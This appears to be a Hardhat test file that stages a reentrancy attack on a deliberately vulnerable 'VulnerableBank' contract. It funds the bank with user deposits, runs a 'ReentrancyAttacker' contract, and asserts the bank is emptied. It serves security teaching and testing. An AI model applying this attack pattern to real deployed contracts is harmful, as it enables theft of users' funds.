const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Reentrancy attack on VulnerableBank", function () {
  it("drains the bank through withdraw()", async function () {
    const [owner, alice, bob, attacker] = await ethers.getSigners();

    const Bank = await ethers.getContractFactory("VulnerableBank");
    const bank = await Bank.deploy();
    await bank.waitForDeployment();
    const bankAddress = await bank.getAddress();

    // Honest users deposit funds
    await bank.connect(alice).deposit({ value: ethers.parseEther("5") });
    await bank.connect(bob).deposit({ value: ethers.parseEther("5") });

    console.log("Bank balance before attack:", ethers.formatEther(await bank.getBalance()), "ETH");

    const Attacker = await ethers.getContractFactory("ReentrancyAttacker");
    const attackerContract = await Attacker.connect(attacker).deploy(bankAddress);
    await attackerContract.waitForDeployment();

    await attackerContract.connect(attacker).attack({ value: ethers.parseEther("1") });

    const bankBalanceAfter = await bank.getBalance();
    console.log("Bank balance after attack: ", ethers.formatEther(bankBalanceAfter), "ETH");
    console.log("Attacker contract balance: ", ethers.formatEther(await ethers.provider.getBalance(await attackerContract.getAddress())), "ETH");

    expect(bankBalanceAfter).to.equal(0n);
  });
});